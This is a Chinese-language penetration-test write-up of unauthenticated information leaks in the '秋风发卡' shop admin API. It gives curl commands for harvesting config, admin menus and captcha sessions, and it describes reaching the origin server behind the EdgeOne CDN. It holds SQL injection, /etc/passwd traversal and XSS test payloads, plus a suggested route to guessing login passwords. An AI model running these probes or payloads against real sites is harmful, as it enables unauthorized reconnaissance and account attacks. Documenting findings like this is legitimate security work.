# 秋风发卡后台 adminApi 零鉴权信息泄露（System/config + auth/checkSafeMode + Common/captchaStart）

## 适用面 / 指纹

- 前端为 Vue 管理端，后端接口统一前缀 `/adminApi/<Controller>/<action>`，驼峰值风格（注意大小写：`adminApi`、`Common/captchaStart`）。
- 响应统一包裹：`{"code":200,"msg":"success","data":{...}}`；异常时 `code` 非 200 且带 `msg`。
- 站点存在 **admin_login_path 路径闸门**：多数后台接口要求从配置的后台路径进入，否则返回
  `{"code":500,"msg":"请使用正确的后台路径访问"}`。本条的三个接口在该闸门白名单内。

## 前置条件

- 目标可达（HTTPS）。
- **零账号、零 Cookie、零 Token**。
- **必须直连**：`curl --noproxy '*'`。经平台 mitm 代理访问该域时 TLS 握手会 `unexpected_eof`，走代理等于全阴性结论。
- `-k`（容忍证书问题），请求头 `Content-Type: application/json`，body 传 `{}`。

## 复现步骤（三条各自独立成立）

### 1) 站点配置 + 完整后台菜单树

```bash
curl -s -k --noproxy '*' -X POST \
  -H 'Content-Type: application/json' -d '{}' \
  https://<target>/adminApi/System/config
```

回显（主体信息已脱敏）：

```json
{"code":200,"msg":"success","data":{
  "website":{"title":"<SITE_TITLE>","copy_right":"<REDACTED>","icp_number":"<REDACTED>","icp_cert":"<REDACTED>"},
  "system":{"menu":[
    {"name":"OrderList","title":"订单列表","path":"order/list","component":"@/views/manage/order/list/index"},
    {"name":"ComplaintList","title":"投诉列表", "...":"..."},
    {"name":"FinanceCash","title":"提现管理", "...":"..."},
    {"name":"SettingChannelPay","title":"收款渠道", "...":"..."},
    {"name":"StatisticsCash","title":"每日提现统计", "...":"..."}
  ]},
  "js":[]
}}
```

判据：HTTP 200 且 `code=200`，`data.website` 非空，`data.system.menu[]` 至少含订单/投诉/提现/收款渠道条目。

### 2) 安全模式状态

```bash
curl -s -k --noproxy '*' -X POST \
  -H 'Content-Type: application/json' -d '{}' \
  https://<target>/adminApi/auth/checkSafeMode
# → 200 {"code":200,"msg":"success","data":{"safe_mode":0}}
```

`safe_mode=0` 表示未开启安全模式；为 1 时后续动作需考虑额外校验。

### 3) 验证码会话签发

```bash
curl -s -k --noproxy '*' -X POST \
  -H 'Content-Type: application/json' -d '{}' \
  https://<target>/adminApi/Common/captchaStart
# → 200 {"code":200,"data":{
#      "img_url":"https://<target>/adminApi/common/captchaImg.html?key=<32位hex>",
#      "check_url":"https://<target>/..."}}
```

判据：返回 `img_url` 且 `key` 为 32 位 hex —— 说明验证码会话可被匿名创建，可直接配合同站登录接口做口令强度验证（先摸登录失败锁定额度再动手）。

## 阴性对照（必须做，用来定性）

```bash
curl -s -k --noproxy '*' -X POST \
  -H 'Content-Type: application/json' -d '{}' \
  https://<target>/adminApi/SystemMenu/all
# → 200 {"code":500,"msg":"请使用正确的后台路径访问","data":[]}
```

含义：站点鉴权并未全局失效，只是上述三个接口豁免了路径闸门。**不要把负控返回 500 误读为「非预期不成立」**，也不要把三个 200 误读为「后台已失守」。

## 同族其它 app 前缀上的副本（不重复计高）

```bash
# 第二份：shopApi
curl -s -k --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  https://<target>/shopApi/System/config        # → 200，同 website 块（含 page_title）

# 第三份：index 应用，Accept 头是 JSON / 静态页的分叉开关
curl -s -k --noproxy '*' -X POST -H 'Accept: application/json' \
  -H 'Content-Type: application/json' -d '{}' \
  https://<target>/index/Api/systemConfig       # → 200 / 1805B JSON
# 不带 Accept: application/json 时只回 2511B 静态「温馨提示」页 —— 最常见的假阴性来源
```

## 源站直连信道（EdgeOne CDN 前置时的绕行验证）

适用：目标前面挂腾讯 EdgeOne，需要判断「是否拿到真实源站、直连增量是什么」。

### A. 源站确权（三重，缺一不能下结论）

1. **首页 md5 双信道比对**：过 CDN 的 `https://<域名>/` 与直连 `https://<源站IP>/`（带 `Host: <域名>`）取回 body 求 md5，完全相同才认。
2. **响应头差异**：直连响应头缺 `eo-log-uuid` / `eo-cache-status`；CDN 侧有 `eo-cache-status: MISS`。
3. **同接口双信道正文一致**：如 `/index/Api/systemConfig` 两边均 200 且正文相同。

### B. 直连取数与 Host

```bash
# 源站通常是多 vhost nginx，必须自带 Host 头
curl -sS -k --noproxy '*' -H 'Host: <域名>' \
  -H 'Content-Type: application/json' -X POST -d '{}' \
  https://<源站IP>/adminApi/System/config
```

### C. 直连增量的正确口径（别夸大）

实测对 `?id=1' union select 1,2,3--`、`/../../../../etc/passwd`、`?x=<script>alert(1)</script>` 三类载荷，CDN 与源站响应 md5 完全相同 —— EdgeOne 并未拦截该组特征。
⇒ 直连拿到的是「无缓存 / 无边缘日志 / 无 CC 计数」，**不是**「绕过 WAF 拦截」。

## /install/ 部署路径泄露

```bash
curl -sS -k --noproxy '*' -H 'Host: <域名>' https://<IP|域名>/install/
# → 200 / 300B 原文：
# 你已经安装过该系统，如果想重新安装，请先删除/public/目录下的 install.lock 文件，然后再安装
```

判据：正文同时出现 `install.lock` 与 `/public/` ⇒ 泄露 ThinkPHP 标准部署根为 `public/`，可直接用于后续路径猜测。

边界（实测）：`/public/install.lock`、`/public/install/`、`/install/step1`、`/static/install` 均 404 ⇒ **只泄露路径，不构成重装面，别误报为「可重装」**。

## 阴性/阳性对照速查（同一站点，一次跑完定性）

```bash
GET /zzz_no_such_path_9f3k2        # 404 / 2308B「File Not Found」基线
GET /api.php                       # 404 / 2308B（该站非 epay 老模板）
POST /admin/login.html、GET /.git/HEAD、GET /.env   # 均 404 / 2308B
GET /runtime/ /runtime/log/ /runtime/cache/        # 403 / 548B（nginx 显式 deny）
POST /merchantApi/user/login -d '{}'               # 200 / 67B {"code":0,"msg":"登录参数有误"}（进入业务参数校验层）
```

## 假阴性排查

1. **TLS 握手断连 / `unexpected_eof`**：本域经 mitm 代理会断，必须 `--noproxy '*'`；同时确认不是 Cloudflare/EdgeOne 挑战页（响应体是 HTML 而非 JSON 则换直连出口）。
2. **走 CDN 还是源站**：两种信道都要试；过 CDN 时可能命中缓存或边缘拦截，源站直连可排除这两项。
3. **大小写**：`adminApi` 是驼峰，`Common/captchaStart` 的 `C`/`S` 大写；小写路径会 404 或落到别的处理器。
4. **Content-Type**：不带 `application/json` 时部分接口返回非 JSON 或 400；统一带 `-H 'Content-Type: application/json' -d '{}'`。
5. **`/index/Api/systemConfig` 只回静态页**：补 `-H 'Accept: application/json'`。
6. **三个接口全 404**：说明不是同一套后台（或后台前缀被改）。改从管理端 SPA bundle 里 `grep -o 'adminApi/[A-Za-z/]*'` 重新提取路径清单。

## 后续衔接

- `system.menu[]` 给出完整功能面（订单/投诉/提现/收款渠道/统计）→ 据此定向探测同名控制器，仍受路径闸门约束，需先找真实后台登录路径（`admin_login_path` 配置值）。
- `checkSafeMode` 的 `safe_mode` 决定是否启用额外安全限制。
- `captchaStart` 的 key + img_url/check_url 可直接喂登录接口，用于后台口令强度验证（注意登录失败锁定，先小样本摸额度）。
- 本条只泄露配置/菜单/验证码会话/部署路径，不直接给出后台权限，定级 low；若后续取得后台写权限，再单独成条。

## 边界与操作纪律

- 全程只读探测，不调用任何配置修改/保存接口。
- 串行、低频；遇 429/锁定即停。
- 正文中运营主体名称、ICP 备案号、增值电信业务证号等均已脱敏，复现时无需这些值。
- 回吐的是菜单元数据与站点配置，不含账号、口令、密钥、订单、买家数据；未登录后台、未导出业务数据。